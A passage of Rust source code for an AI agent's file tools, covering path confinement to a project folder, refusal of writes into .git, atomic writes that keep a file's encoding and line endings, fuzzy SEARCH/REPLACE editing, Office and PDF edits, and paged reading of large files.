//! Files inside a working folder, the way a careful engineer edits them.

use chuck_win::names::{slashed, Real};
use crate::letters::{letters_of, read_text, Letters};
use crate::blocks::{edit_pairs, edits, halves};
use std::fs;
use std::path::{Component, Path, PathBuf};

pub const MAX_FILE_BYTES: usize = 64 << 20;

#[derive(Debug, Clone, PartialEq, thiserror::Error)]
pub enum FsError {
    #[error("{0}")]
    Refused(String),
    #[error("{0}")]
    Failed(String),
}

/// Resolve `rel` inside `root`. Absolute paths are accepted only when they
/// already point inside the folder; `..`, `~` elsewhere, backslashes and
/// symlinks that lead out are refused (never quietly rewritten).
pub fn safe(root: &Path, rel: &str) -> Result<PathBuf, FsError> {
    let rel = rel.trim();
    if rel.is_empty() {
        return Err(FsError::Refused("no filename given".into()));
    }
    // (Windows' own way to write a path is fine there, and so is that of its bash)
    let as_here = cfg!(windows).then(|| chuck_win::names::from_the_shell(rel)).filter(|p| p.is_absolute());
    let absolute = as_here.is_some() || rel.starts_with('/');
    let as_here = as_here.map(|p| p.to_string_lossy().into_owned());
    let turned = cfg!(windows).then(|| rel.replace('\\', "/"));
    let rel = as_here.as_deref().or(turned.as_deref()).unwrap_or(rel);
    let base = root.real().map_err(|e| FsError::Failed(format!("no such folder {}: {e}", root.display())))?;
    let rel_owned: String;
    let rel = if absolute || rel.starts_with('~') {
        let home = std::env::var("HOME").unwrap_or_default();
        let abs = if let Some(r) = rel.strip_prefix('~') { format!("{home}{r}") } else { rel.to_string() };
        let abs = PathBuf::from(abs);
        let resolved = resolve_existing(&abs);
        match resolved.strip_prefix(&base) {
            Ok(r) => {
                // the project folder itself, by its full path: "."
                rel_owned = if r.as_os_str().is_empty() { ".".into() } else { slashed(r) };
                rel_owned.as_str()
            }
            _ => return Err(FsError::Refused(format!("give a path inside the project ({}), not {rel:?}",
                                                     base.display()))),
        }
    } else {
        rel
    };
    if rel.contains('\\') {
        return Err(FsError::Refused("use forward slashes".into()));
    }
    // `.` is here (`read .`, `./src/x`); `..` and its look-alikes never are
    for part in rel.split('/').filter(|p| !p.is_empty() && *p != ".") {
        if part.chars().all(|c| c == '.') || part.starts_with("..") || part.contains('\0') {
            return Err(FsError::Refused(format!("path segment not allowed: {part:?}")));
        }
    }
    let p = resolve_existing(&base.join(rel));
    if p != base && !p.starts_with(&base) {
        return Err(FsError::Refused(format!("path escapes the project: {rel}")));
    }
    Ok(p)
}

/// Canonicalize the longest existing prefix (so a symlink in the middle is
/// followed), then append the rest.
fn resolve_existing(p: &Path) -> PathBuf {
    let mut existing = p.to_path_buf();
    let mut tail: Vec<std::ffi::OsString> = Vec::new();
    loop {
        if let Ok(c) = existing.real() {
            let mut out = c;
            for t in tail.iter().rev() {
                out.push(t);
            }
            return normalize(&out);
        }
        match (existing.file_name().map(|s| s.to_os_string()), existing.parent()) {
            (Some(name), Some(parent)) => {
                tail.push(name);
                existing = parent.to_path_buf();
            }
            _ => return normalize(p),
        }
    }
}

fn normalize(p: &Path) -> PathBuf {
    let mut out = PathBuf::new();
    for c in p.components() {
        match c {
            Component::ParentDir => {
                out.pop();
            }
            Component::CurDir => {}
            other => out.push(other),
        }
    }
    out
}

/// Where an agent may write: inside the project, and never into git's own
/// files (a hook written there runs the next time you commit).
pub fn writable(root: &Path, rel: &str) -> Result<PathBuf, FsError> {
    let p = safe(root, rel)?;
    let base = root.real().unwrap_or_else(|_| root.to_path_buf());
    let inside = p.strip_prefix(&base).unwrap_or(&p);
    if inside.components().any(|c| c.as_os_str() == ".git") {
        return Err(FsError::Refused("git's own files (.git/: hooks, config) aren't edited directly — use git \
            commands".into()));
    }
    Ok(p)
}

/// Replace a file's contents all at once: a crash midway leaves the old
/// version, never half of the new one. The mode is kept.
fn write_atomic(p: &Path, data: &[u8]) -> std::io::Result<()> {
    let name = p.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
    let tmp = p.with_file_name(format!(".{name}.chuck-{}", std::process::id()));
    let r = chuck_office::scratch::write_as(&tmp, p, data).and_then(|()| fs::rename(&tmp, p));
    if r.is_err() {
        let _ = fs::remove_file(&tmp);
    }
    r
}

pub fn read_keep(p: &Path) -> std::io::Result<String> {
    crate::letters::read_exact(p).map(|t| t.0)
}

fn unwritten(rel: &str, e: &std::io::Error) -> FsError {
    let full = if e.kind() == std::io::ErrorKind::StorageFull { "the disk is full: " } else { "" };
    FsError::Failed(format!("couldn't write {rel}: {full}{e}"))
}

/// A text file written in the letters it's kept in. (what there is to say of that)
/// `turn`: a file they don't suffice for becomes UTF-8; else that is refused.
fn put(p: &Path, rel: &str, text: &str, l: Letters, turn: bool) -> Result<Option<String>, FsError> {
    let (bytes, note) = match (l.bytes(text), l.name()) {
        (Ok(b), name) => (b, name.map(|n| format!("in {n}, as it was"))),
        (Err(c), Some(n)) if turn => (text.as_bytes().to_vec(), Some(format!("it is UTF-8 now: {n}, which it was in, has no “{c}”"))),
        (Err(c), n) => return Err(FsError::Refused(format!("{rel} is kept in {}, which has no “{c}”: say it with other signs, or turn the file into UTF-8 first (iconv)", n.unwrap_or("UTF-8")))),
    };
    write_atomic(p, &bytes).map_err(|e| unwritten(rel, &e))?;
    Ok(note)
}

/// "\r\n" when every line of the file ends in CRLF.
pub fn eol_of(text: &str) -> &'static str {
    let n = text.matches('\n').count();
    if n > 0 && text.matches("\r\n").count() == n { "\r\n" } else { "\n" }
}

fn with_eol(text: &str, eol: &str) -> String {
    if eol == "\n" { text.to_string() } else { text.replace("\r\n", "\n").replace('\n', eol) }
}

/// Before/after of one change, for the diff, the checkpoint and the evidence.
#[derive(Clone, Debug, PartialEq)]
pub struct Change {
    pub rel: String,
    pub path: PathBuf,
    pub before: Option<String>,
    pub after: Option<String>,
    /// What else there is to say (the letters the file is kept in).
    pub note: Option<String>,
}

impl Change {
    pub fn diff(&self) -> (String, usize, usize) {
        unified(&self.rel, self.before.as_deref(), self.after.as_deref())
    }
}

/// Write a whole file. A Windows file stays a Windows file; a script is made
/// executable.
pub fn write_file(root: &Path, rel: &str, content: &str) -> Result<Change, FsError> {
    let p = writable(root, rel)?;
    if p.is_dir() {
        return Err(FsError::Refused(format!("{rel} is a folder")));
    }
    if content.len() > MAX_FILE_BYTES {
        return Err(FsError::Refused(format!("file too large ({} MB is the most)", MAX_FILE_BYTES >> 20)));
    }
    let (before, letters) = match read_text(&p) {
        Ok((t, l)) => (Some(t), l),
        Err(_) => (None, Letters::Utf8),
    };
    // (the mark in front is the file's, and not twice)
    let mut data = if letters == Letters::Utf8 { content } else { content.trim_start_matches('\u{feff}') }.to_string();
    if !data.contains('\r') {
        if let Some(b) = &before {
            data = with_eol(&data, eol_of(b));
        }
    }
    if let Some(parent) = p.parent() {
        fs::create_dir_all(parent).map_err(|e| unwritten(rel, &e))?;
    }
    let note = put(&p, rel, &data, letters, true)?;
    // (whether something may be started is no matter of the file on Windows)
    #[cfg(unix)]
    if p.extension().is_some_and(|e| e == "sh") || data.starts_with("#!") {
        use std::os::unix::fs::PermissionsExt;
        if let Ok(m) = fs::metadata(&p) {
            let mut perm = m.permissions();
            perm.set_mode(perm.mode() | 0o755);
            let _ = fs::set_permissions(&p, perm);
        }
    }
    Ok(Change { rel: rel_of(root, &p), path: p, before, after: Some(data), note })
}

/// Add to the end of a file (created when missing): a big file written in
/// parts. The file's own line endings are kept.
pub fn append_file(root: &Path, rel: &str, content: &str) -> Result<Change, FsError> {
    let p = writable(root, rel)?;
    if p.is_dir() {
        return Err(FsError::Refused(format!("{rel} is a folder")));
    }
    let before = if p.is_file() {
        Some(read_keep(&p).map_err(|e| FsError::Failed(format!("couldn't read {rel}: {e}")))?)
    } else {
        None
    };
    let mut whole = before.clone().unwrap_or_default();
    // the part goes on a line of its own, and its lines end as the others do
    let eol = eol_of(&whole);
    if !whole.is_empty() && !whole.ends_with('\n') {
        whole.push_str(eol);
    }
    whole.push_str(&with_eol(content, eol));
    let mut ch = write_file(root, rel, &whole)?;
    ch.before = before;
    Ok(ch)
}

fn rel_of(root: &Path, p: &Path) -> String {
    let base = root.real().unwrap_or_else(|_| root.to_path_buf());
    p.strip_prefix(&base).map(slashed).unwrap_or_else(|_| slashed(p))
}

/// Locate `needle` ignoring trailing whitespace on each line, only when the
/// match is unique.
fn loose_find(hay: &str, needle: &str) -> Option<(usize, usize)> {
    let hl: Vec<&str> = hay.split('\n').collect();
    let nl: Vec<&str> = needle.split('\n').map(str::trim_end).collect();
    if nl.len() > hl.len() {
        return None;
    }
    let mut hit = None;
    for i in 0..=hl.len() - nl.len() {
        if hl[i..i + nl.len()].iter().map(|l| l.trim_end()).eq(nl.iter().copied()) {
            if hit.is_some() {
                return None;
            }
            hit = Some(i);
        }
    }
    let i = hit?;
    let start: usize = hl[..i].iter().map(|l| l.len() + 1).sum();
    let end = start + hl[i..i + nl.len()].join("\n").len();
    Some((start, end))
}

/// Locate `needle` quoted at the wrong depth: every line of the match is the
/// needle's line with the same indentation added (or taken away), only when
/// the match is unique. Returns the span and the replacement re-indented
/// the same way, so the edit lands at the file's depth.
fn shifted_find(hay: &str, needle: &str, repl: &str) -> Option<(usize, usize, String)> {
    let hl: Vec<&str> = hay.split('\n').collect();
    let nl: Vec<&str> = needle.trim_matches('\n').split('\n').map(str::trim_end).collect();
    let lead = |l: &str| l.len() - l.trim_start().len();
    let first = nl.iter().position(|l| !l.trim().is_empty())?;
    if nl.len() > hl.len() || nl.iter().filter(|l| !l.trim().is_empty()).count() < 1 {
        return None;
    }
    // (taken away from the needle, added): how the needle's lines become the file's
    let shift = |i: usize| -> Option<(String, String)> {
        let (h, n) = (hl[i + first].trim_end(), nl[first]);
        let (hi, ni) = (&h[..lead(h)], &n[..lead(n)]);
        let (cut, add) = match hi.strip_prefix(ni) {
            Some(extra) => ("", extra),
            None => (ni.strip_prefix(hi)?, ""),
        };
        for (k, n) in nl.iter().enumerate() {
            let h = hl[i + k].trim_end();
            if n.trim().is_empty() {
                if !h.trim().is_empty() { return None; }
                continue;
            }
            let body = n.strip_prefix(cut)?;
            if h.strip_prefix(add)? != body { return None; }
        }
        Some((cut.to_string(), add.to_string()))
    };
    let mut hit = None;
    for i in 0..=hl.len() - nl.len() {
        if let Some(sh) = shift(i) {
            if hit.is_some() {
                return None;
            }
            hit = Some((i, sh));
        }
    }
    let (i, (cut, add)) = hit?;
    if cut.is_empty() && add.is_empty() {
        return None; // the same depth: the exact and loose matches decide
    }
    let start: usize = hl[..i].iter().map(|l| l.len() + 1).sum();
    let end = start + hl[i..i + nl.len()].join("\n").len();
    let moved: Vec<String> = repl.split('\n').map(|l| if l.trim().is_empty() { l.to_string() } else {
        format!("{add}{}", l.strip_prefix(cut.as_str()).unwrap_or(l))
    }).collect();
    Some((start, end, moved.join("\n")))
}

/// What each step to the right is made of: a tab, or so many spaces. (None: nothing in it stands to the right.)
pub(crate) fn step_of<'a>(lines: impl Iterator<Item = &'a str>) -> Option<String> {
    let (mut tabs, mut spaced, mut by) = (0, 0, 0usize);
    for l in lines.filter(|l| !l.trim().is_empty()) {
        let lead = &l[..l.len() - l.trim_start().len()];
        if lead.starts_with('\t') {
            tabs += 1;
        } else if lead.len() > 1 {
            spaced += 1;
            let (mut a, mut b) = (by, lead.len());
            while b > 0 { (a, b) = (b, a % b) }
            by = a;
        }
    }
    if tabs > spaced { Some("\t".into()) } else if by > 1 { Some(" ".repeat(by)) } else { None }
}

/// The same words, set in with other steps than the file has: with spaces where it has tabs (as every script of Godot does), or
/// four where it has two. An AI can't see the difference. What takes its place is set in as the file is. Only where it fits in
/// one place.
fn stepped_find(text: &str, search: &str, repl: &str) -> Option<(usize, usize, String)> {
    // (these very lines, however far they are set in, stand there once)
    let (all, want): (Vec<&str>, Vec<&str>) = (text.lines().map(str::trim).collect(), search.trim_end().lines().map(str::trim).collect());
    if want.is_empty() || all.windows(want.len()).filter(|w| **w == want[..]).count() != 1 { return None }
    let theirs = step_of(search.lines().chain(repl.lines()))?;
    let own = step_of(text.lines())?;
    let fours = if theirs == "\t" { vec!["\t".to_string()] } else { [theirs.len(), 4, 2, 8].iter().filter(|n| theirs.len() % **n == 0).map(|n| " ".repeat(*n)).collect() };
    let turned = |t: &str, from: &str| t.split('\n').map(|l| {
        let (mut n, mut rest) = (0, l);
        while let Some(r) = rest.strip_prefix(from) { (n, rest) = (n + 1, r) }
        own.repeat(n) + rest
    }).collect::<Vec<_>>().join("\n");
    fours.iter().filter(|f| **f != own).find_map(|f| {
        let (s, r) = (turned(search, f), turned(repl, f));
        match text.matches(s.as_str()).count() {
            1 => text.find(s.as_str()).map(|a| (a, a + s.len(), r)),
            0 => loose_find(text, &s).map(|(a, b)| (a, b, r.clone())).or_else(|| shifted_find(text, &s, &r)),
            _ => None,
        }
    })
}

/// Changing a Word, Excel or PowerPoint file in place; (the change, what
/// came of it).
pub fn edit_office(root: &Path, rel: &str, body: &str) -> Result<(Change, String), FsError> {
    let p = writable(root, rel)?;
    if !p.is_file() {
        return Err(FsError::Refused(format!("no such file: {rel}")));
    }
    let sheet = matches!(chuck_office::ext(&p).as_str(), "xlsx" | "xlsm" | "xltx");
    let mut pairs: Vec<(String, String)> = edit_pairs(body).into_iter().map(|(a, b)| (without_line_numbers(&a).unwrap_or(a), b)).collect();
    if pairs.is_empty() && sheet {
        // cells said plainly: `B7 = 42` lines
        pairs = vec![(String::new(), body.to_string())];
    }
    if pairs.is_empty() {
        return Err(FsError::Refused("no SEARCH/REPLACE block found — use <<<<<<< SEARCH / ======= / >>>>>>> REPLACE".into()));
    }
    let before = chuck_office::say(&p).and_then(|t| t.ok());
    let said = chuck_office::edit::edit(&p, &pairs).map_err(|e| FsError::Refused(format!("{rel}: {e}")))?;
    let after = chuck_office::say(&p).and_then(|t| t.ok());
    Ok((Change { rel: rel_of(root, &p), path: p, before, after, note: None }, said))
}

/// Changing a PDF: its form filled in, words and pictures put on its pages,
/// its pages kept, turned or added to. (`find`: where a file named in it is)
pub fn edit_pdf(root: &Path, rel: &str, body: &str, find: &dyn Fn(&str) -> Option<PathBuf>) -> Result<(Change, chuck_office::pdf::Edited), FsError> {
    let p = writable(root, rel)?;
    if !p.is_file() {
        return Err(FsError::Refused(format!("no such file: {rel}")));
    }
    let pairs = edit_pairs(body);
    // (an edit always comes as old and new from some: with nothing old, the new is what to do)
    let lines = if pairs.is_empty() { body.to_string() } else if pairs.iter().all(|p| p.0.trim().is_empty()) {
        pairs.into_iter().map(|p| p.1).collect::<Vec<_>>().join("\n")
    } else {
        return Err(FsError::Refused(chuck_office::pdf::HOW.into()));
    };
    let before = chuck_office::say(&p).and_then(|t| t.ok());
    let done = chuck_office::pdf::edit(&p, &lines, find).map_err(|e| FsError::Refused(format!("{rel}: {e}")))?;
    let after = chuck_office::say(&p).and_then(|t| t.ok());
    Ok((Change { rel: rel_of(root, &p), path: p, before, after, note: None }, done))
}

/// SEARCH text copied from a `read` page keeps its line numbers ("  229  if
/// (x) {"): without them, when every line has one.
fn without_line_numbers(search: &str) -> Option<String> {
    static RX: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    let rx = RX.get_or_init(|| regex::Regex::new(r"^\s*\d+  ").expect("valid regex"));
    let lines: Vec<&str> = search.split('\n').collect();
    if !lines.iter().filter(|l| !l.trim().is_empty()).all(|l| rx.is_match(l)) {
        return None;
    }
    Some(lines.iter().map(|l| rx.replace(l, "").into_owned()).collect::<Vec<_>>().join("\n"))
}

/// Where in `text` the SEARCH was most likely meant: the lines around the
/// best match of its first line, exactly as the file has them.
fn nearest(text: &str, search: &str) -> Option<String> {
    let want = search.lines().map(str::trim).find(|l| l.len() >= 3)?;
    let lines: Vec<&str> = text.lines().collect();
    let score = |l: &str| {
        let l = l.trim();
        if l == want { return usize::MAX; }
        // words in common, then a shared start
        let words = want.split(|c: char| !c.is_alphanumeric() && c != '_').filter(|w| w.len() > 1)
            .filter(|w| l.contains(*w)).count();
        words * 100 + l.chars().zip(want.chars()).take_while(|(a, b)| a == b).count()
    };
    let (i, best) = lines.iter().enumerate().map(|(i, l)| (i, score(l))).max_by_key(|(_, s)| *s)?;
    if best < 100 {
        return None;
    }
    let n = search.lines().count().max(1);
    let (a, b) = (i.saturating_sub(2), (i + n + 2).min(lines.len()));
    Some(format!("near line {}:\n{}", i + 1, lines[a..b].join("\n")))
}

/// Apply SEARCH/REPLACE blocks: all or nothing. An empty SEARCH on a file
/// that doesn't exist creates it.
pub fn edit_file(root: &Path, rel: &str, body: &str) -> Result<Change, FsError> {
    let p = writable(root, rel)?;
    let blocks = edits(body);
    if blocks.is_empty() {
        return Err(FsError::Refused("no SEARCH/REPLACE block found — use <<<<<<< SEARCH / ======= / >>>>>>> REPLACE".into()));
    }
    if !p.exists() {
        if let ([(old, new)], true) = (&edit_pairs(body)[..], blocks.len() == 1) {
            if old.trim().is_empty() {
                return write_file(root, rel, &format!("{new}\n"));
            }
        }
        return Err(FsError::Refused(format!("no such file: {rel} (read it first, or write it)")));
    }
    let (raw, letters) = crate::letters::read_exact(&p).map_err(|e| FsError::Failed(format!("couldn't read {rel}: {e}")))?;
    let eol = eol_of(&raw);
    let mut text = if eol == "\r\n" { raw.replace("\r\n", "\n") } else { raw.clone() };
    for (n, block) in blocks.iter().enumerate() {
        let n = n + 1;
        let (search, repl) = &halves(block, &|old| {
            let old = without_line_numbers(old).unwrap_or_else(|| old.to_string());
            !old.trim().is_empty() && (text.contains(&old) || loose_find(&text, &old).is_some())
        });
        if search.trim().is_empty() {
            return Err(FsError::Refused(format!("block {n}: empty SEARCH on an existing file")));
        }
        if search.lines().any(|l| l.trim_start_matches('>').trim() == "REPLACE" && l.starts_with(">>>>>")) {
            return Err(FsError::Refused(format!("block {n} has no ======= line between the old text and the new")));
        }
        // quoted from a read page with its line numbers: the lines without them
        let unnumbered = if text.contains(search.as_str()) { None } else { without_line_numbers(search) };
        let search = unnumbered.as_ref().unwrap_or(search);
        match text.matches(search.as_str()).count() {
            1 => text = text.replacen(search.as_str(), repl, 1),
            0 => match loose_find(&text, search).map(|(a, b)| (a, b, repl.clone()))
                .or_else(|| shifted_find(&text, search, repl)).or_else(|| stepped_find(&text, search, repl))
            {
                Some((a, b, new)) => text = format!("{}{}{}", &text[..a], new, &text[b..]),
                None => return Err(FsError::Refused(match nearest(&text, search) {
                    Some(near) => format!("block {n}: SEARCH text not found in {rel}. The file has, {near}\n\
                        (quote those lines exactly, without line numbers{})", if text.lines().filter(|l| l.starts_with('\t')).count() > text.lines().filter(|l| l.starts_with("  ")).count() { "; it is set in with tabs" } else { "" }),
                    None => format!("block {n}: SEARCH text not found in {rel} — read the file and quote the current \
                        lines exactly"),
                })),
            },
            c => return Err(FsError::Refused(format!(
                "block {n}: SEARCH matches {c} places in {rel} — include more surrounding lines so it is unique"))),
        }
    }
    let data = with_eol(&text, eol);
    let note = put(&p, rel, &data, letters, false)?;
    Ok(Change { rel: rel_of(root, &p), path: p, before: Some(raw), after: Some(data), note })
}

pub fn delete_file(root: &Path, rel: &str) -> Result<Change, FsError> {
    let p = writable(root, rel)?;
    if p == root.real().unwrap_or_else(|_| root.to_path_buf()) {
        return Err(FsError::Refused("that's the whole project".into()));
    }
    let before = if p.is_file() { read_text(&p).ok().map(|t| t.0) } else { None };
    if p.is_dir() {
        fs::remove_dir_all(&p).map_err(|e| FsError::Failed(e.to_string()))?;
    } else if p.exists() || p.is_symlink() {
        fs::remove_file(&p).map_err(|e| FsError::Failed(e.to_string()))?;
    } else {
        return Err(FsError::Refused(format!("no such file: {rel}")));
    }
    Ok(Change { rel: rel_of(root, &p), path: p, before, after: None, note: None })
}

/// A page of a file: numbered lines `start..end` (1-based), at most `limit`
/// characters, ending with the exact call for the next page when cut.
/// `path`, `path:120`, `path:120-400`, and the other ways a range gets
/// written (`path:120:400`, `path:120,400`, `path#L120-L400`, `path 120-400`):
/// (path, first line, last line). A name that exists as written is a name.
pub fn page_spec<'a>(root: &Path, spec: &'a str) -> (&'a str, usize, Option<usize>) {
    static RX: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    let rx = RX.get_or_init(|| regex::Regex::new(
        r"^(.+?)(?::\s*|#L|\s+)(\d+)(?:\s*(?:-|:|,|\.\.)\s*L?(\d*))?$").expect("valid regex"));
    let spec = spec.trim();
    if root.join(spec).exists() {
        return (spec, 1, None);
    }
    match rx.captures(spec) {
        Some(c) => {
            let path = c.get(1).map_or(spec, |m| m.as_str().trim_end());
            let start = c[2].parse().unwrap_or(1usize).max(1);
            let end = c.get(3).and_then(|m| m.as_str().parse().ok()).filter(|e| *e >= start);
            (path, start, end)
        }
        None => (spec, 1, None),
    }
}

/// What a kind of file says that another part of Chuck reads (a mail).
type Also = fn(&Path) -> Option<String>;
static ALSO: std::sync::OnceLock<Also> = std::sync::OnceLock::new();

/// Files `f` can put into words are read as those words.
pub fn also_reads(f: Also) {
    let _ = ALSO.set(f);
}

/// The most of one line a read shows.
const LONG_LINE: usize = 2000;

pub fn read_page(root: &Path, spec: &str, limit: usize) -> Result<String, FsError> {
    let (path, start, end) = page_spec(root, spec);
    page_at(&safe(root, path)?, path, (start, end), limit)
}

/// The same of a file that lies elsewhere, called as whoever asked for it calls it; `lines` as they stand after its
/// name (`:10-20`, or nothing).
pub fn read_there(p: &Path, called: &str, lines: &str, limit: usize) -> Result<String, FsError> {
    let mut l = lines.trim_start_matches(':').splitn(2, |c: char| !c.is_ascii_digit()).map(|n| n.trim_matches(|c: char| !c.is_ascii_digit()).parse::<usize>().ok());
    let start = l.next().flatten().unwrap_or(1).max(1);
    page_at(p, called, (start, l.next().flatten().filter(|e| *e >= start)), limit)
}

fn page_at(p: &Path, path: &str, (start, end): (usize, Option<usize>), limit: usize) -> Result<String, FsError> {
    let meta = fs::metadata(p).map_err(|e| FsError::Failed(format!("{path}: {e}")))?;
    if meta.is_dir() {
        let mut names: Vec<String> = fs::read_dir(p).map_err(|e| FsError::Failed(e.to_string()))?
            .flatten().map(|e| {
                let n = e.file_name().to_string_lossy().into_owned();
                if e.path().is_dir() { n + "/" } else { n }
            }).collect();
        names.sort();
        return Ok(format!("{path}/ — {} entries\n{}", names.len(), names.join("\n")));
    }
    if !meta.is_file() {
        return Err(FsError::Refused(format!("{path} isn't a regular file")));
    }
    let also = ALSO.get().and_then(|f| f(p));
    let kept = |page: String, l: crate::letters::Letters| match l.name() {
        // (what a program that reads it has to be told)
        Some(n) => format!("{page}[it is kept in {n}, not plain UTF-8: a program has to be told, as in Python's open(…, encoding=\"{}\"); ```edit``` and ```write``` keep it so]\n", l.codec()),
        None => page,
    };
    if meta.len() > BIG && also.is_none() {
        // (a document this big is read by what knows it, below)
        let e = chuck_office::ext(p);
        // (a table is looked at whole, for rows that don't fit)
        let table = matches!(e.as_str(), "csv" | "tsv") && meta.len() < 80 << 20;
        if !(table || e == "pdf" || chuck_office::read::can(&e)) {
            if let Some((page, l)) = big_page(p, path, start, end, limit).map_err(|e| FsError::Failed(e.to_string()))? {
                return Ok(kept(page, l));
            }
        }
        if meta.len() > 400 << 20 {
            return Err(FsError::Refused(format!("{path} is {} MB, and no plain text: take the part you need with a command that knows its kind", meta.len() >> 20)));
        }
    }
    let text = if let Some(said) = also {
        said
    } else if let Some(said) = chuck_office::say(p) {
        let t = said.map_err(|e| FsError::Failed(if e == chuck_office::lock::LOCKED {
            format!("{path}: {e}. ```read {path} password: …``` opens it with the one the user gave (ask for it, if they didn't)")
        } else { format!("{path}: {e}") }))?;
        if t.trim().is_empty() {
            return Err(FsError::Refused(format!("{path} {NO_WORDS}: see it with ```look {path}```")));
        }
        t
    } else {
        let bytes = fs::read(p).map_err(|e| FsError::Failed(e.to_string()))?;
        let Some(l) = letters_of(&bytes) else {
            return Err(FsError::Refused(format!("{path} is a binary file ({}): a command that knows its kind can say more (file, strings, sqlite3, exiftool…)", kind_of(&bytes))));
        };
        return Ok(kept(page_of(path, &l.text(&bytes), start, end, limit), l));
    };
    Ok(page_of(path, &text, start, end, limit))
}

/// What is said of a document that is only pictures of its pages.
pub const NO_WORDS: &str = "has no words in it, only pictures (a scan)";

fn kind_of(b: &[u8]) -> &'static str {
    const KINDS: &[(&[u8], &str)] = &[(b"\x7fELF", "a program"), (b"SQLite format 3", "an SQLite database"), (b"\x89PNG", "a picture"), (b"\xff\xd8", "a picture"), (b"GIF8", "a picture"), (b"RIFF", "a picture, sound or film"),
        (b"PK", "a zip archive"), (b"\x1f\x8b", "compressed with gzip"), (b"\xfd7zXZ", "compressed with xz"), (b"\x28\xb5\x2f\xfd", "compressed with zstd"), (b"7z\xbc\xaf", "a 7z archive"), (b"Rar!", "a rar archive"),
        (b"ID3", "music"), (b"OggS", "sound or film"), (b"fLaC", "music"), (b"\x1aE\xdf\xa3", "a film"), (b"MZ", "a Windows program")];
    if b.get(4..8) == Some(b"ftyp") {
        return "a film or photo";
    }
    KINDS.iter().find(|(k, _)| b.starts_with(k)).map_or("of a kind I don't know", |k| k.1)
}

/// A page being put together from the lines of a file, one after the other.
struct Page<'a> {
    path: &'a str,
    start: usize,
    end: Option<usize>,
    limit: usize,
    out: String,
    /// The last line shown, how many there are, and whether the page is full.
    last: usize,
    total: usize,
    full: bool,
    /// Of what didn't fit: how it ends, and what all of it is made of.
    tail: std::collections::VecDeque<String>,
    kinds: Option<crate::kinds::Kinds>,
}

/// So much of a log is shown of its beginning and of its end, with its kinds of lines.
const ENDS: usize = 12;

/// A table with more lines than this is shown by its first ones and what its columns hold.
const LONG_TABLE: usize = 200;

impl<'a> Page<'a> {
    fn new(path: &'a str, start: usize, end: Option<usize>, limit: usize) -> Page<'a> {
        Page { path, start, end, limit, out: String::new(), last: start.saturating_sub(1), total: 0, full: false, tail: Default::default(), kinds: (start == 1 && end.is_none()).then(Default::default) }
    }

    fn row(n: usize, l: &str) -> String {
        // one line of a minified or generated file can be a megabyte: shown in part, and said so
        match l.char_indices().nth(LONG_LINE) {
            Some((cut, _)) => format!("{n:>5}  {} … (this line is {} characters: a minified or generated file? grep in it for what you need)\n", &l[..cut], l.chars().count()),
            None => format!("{n:>5}  {l}\n"),
        }
    }

    fn add(&mut self, l: &str) {
        self.total += 1;
        let n = self.total;
        if let Some(k) = &mut self.kinds {
            k.add(n, l);
        }
        if n < self.start || self.end.is_some_and(|e| n > e) {
            return;
        }
        if !self.full {
            let row = Page::row(n, l);
            self.full = self.out.len() + row.len() > self.limit && !self.out.is_empty();
            if !self.full {
                self.out.push_str(&row);
                self.last = n;
                return;
            }
        }
        if self.kinds.is_some() {
            let mut was = if self.tail.len() >= ENDS { self.tail.pop_front().unwrap_or_default() } else { String::new() };
            was.clear();
            was.push_str(l);
            self.tail.push_back(was);
        }
    }

    /// (`more`: what else is to be said of the file)
    fn done(self, more: &str) -> String {
        let (path, total, last) = (self.path, self.total, self.last);
        let cut = last < self.end.unwrap_or(total).min(total);
        let count = if total == 1 { "1 line".to_string() } else { format!("{total} lines") };
        if let Some(kinds) = self.kinds.filter(|_| cut).and_then(|k| k.say()) {
            let first: String = self.out.split_inclusive('\n').take(ENDS).collect();
            let from = total + 1 - self.tail.len();
            let end: String = self.tail.iter().enumerate().map(|(i, l)| Page::row(from + i, l)).collect();
            return format!("{path} ({count})\n{first}…\n{end}{more}\n{kinds}\n[any part of it: ```read {path}:<line>-<line>``` or ```grep <pattern> {path}```]\n");
        }
        // (a long table whose columns are known: its first rows show how it is written)
        if more.contains(" looked at, column by column") && total > LONG_TABLE {
            let first: String = self.out.split_inclusive('\n').take(LONG_TABLE / 5).collect();
            return format!("{path} ({count})\n{first}… {} more lines — any part of them: ```read {path}:{}-{}```\n{more}", total - LONG_TABLE / 5, LONG_TABLE / 5 + 1, LONG_TABLE);
        }
        let next = if cut { format!("… {} more lines — continue with ```read {path}:{}```\n", total - last, last + 1) } else { String::new() };
        format!("{path} ({count})\n{}{next}{more}", self.out)
    }
}

fn page_of(path: &str, text: &str, start: usize, end: Option<usize>, limit: usize) -> String {
    let mut page = Page::new(path, start, end, limit);
    text.lines().for_each(|l| page.add(l));
    let ext = path.rsplit_once('.').map(|(_, e)| e.to_lowercase()).unwrap_or_default();
    let more = match ext.as_str() {
        _ if start > 1 || end.is_some() => String::new(),
        "csv" | "tsv" => ragged(path, text).unwrap_or_default() + &crate::columns::of(text).unwrap_or_default(),
        "xlsx" | "xlsm" | "xltx" | "xls" | "ods" => crate::columns::of_sheets(text).unwrap_or_default(),
        _ => String::new(),
    };
    page.done(&more)
}

/// From this size on a file isn't taken into memory to be read.
const BIG: u64 = 8 << 20;

/// The same of a file of any size, line by line. None: its lines don't end
/// where a byte says so (UTF-16), or it is no text.
fn big_page(p: &Path, path: &str, start: usize, end: Option<usize>, limit: usize) -> std::io::Result<Option<(String, crate::letters::Letters)>> {
    use std::io::{BufRead, Read, Seek};
    let mut f = fs::File::open(p)?;
    let mut some = Vec::new();
    Read::take(&mut f, 1 << 20).read_to_end(&mut some)?;
    let Some(mut l) = crate::letters::Lines::new(&some) else { return Ok(None) };
    drop(some);
    f.rewind()?;
    let (mut r, mut line, mut page) = (std::io::BufReader::with_capacity(1 << 17, f), Vec::new(), Page::new(path, start, end, limit));
    let t0 = std::time::Instant::now();
    let mut more = String::new();
    while { line.clear(); r.read_until(b'\n', &mut line)? > 0 } {
        let b = line.strip_suffix(b"\n").unwrap_or(&line);
        page.add(&l.text(b.strip_suffix(b"\r").unwrap_or(b)));
        // (a file of a hundred gigabytes: what was read says what it is)
        if page.total % 4096 == 0 && t0.elapsed().as_secs() > 60 {
            more = "[it is so big that only this much of it was looked at in a minute]\n".into();
            break;
        }
    }
    Ok(Some((page.done(&more), l.letters)))
}

/// A table with a few rows that don't fit the others (a comma in the text
/// without quotes): what reads it by columns gets those wrong, silently.
fn ragged(path: &str, text: &str) -> Option<String> {
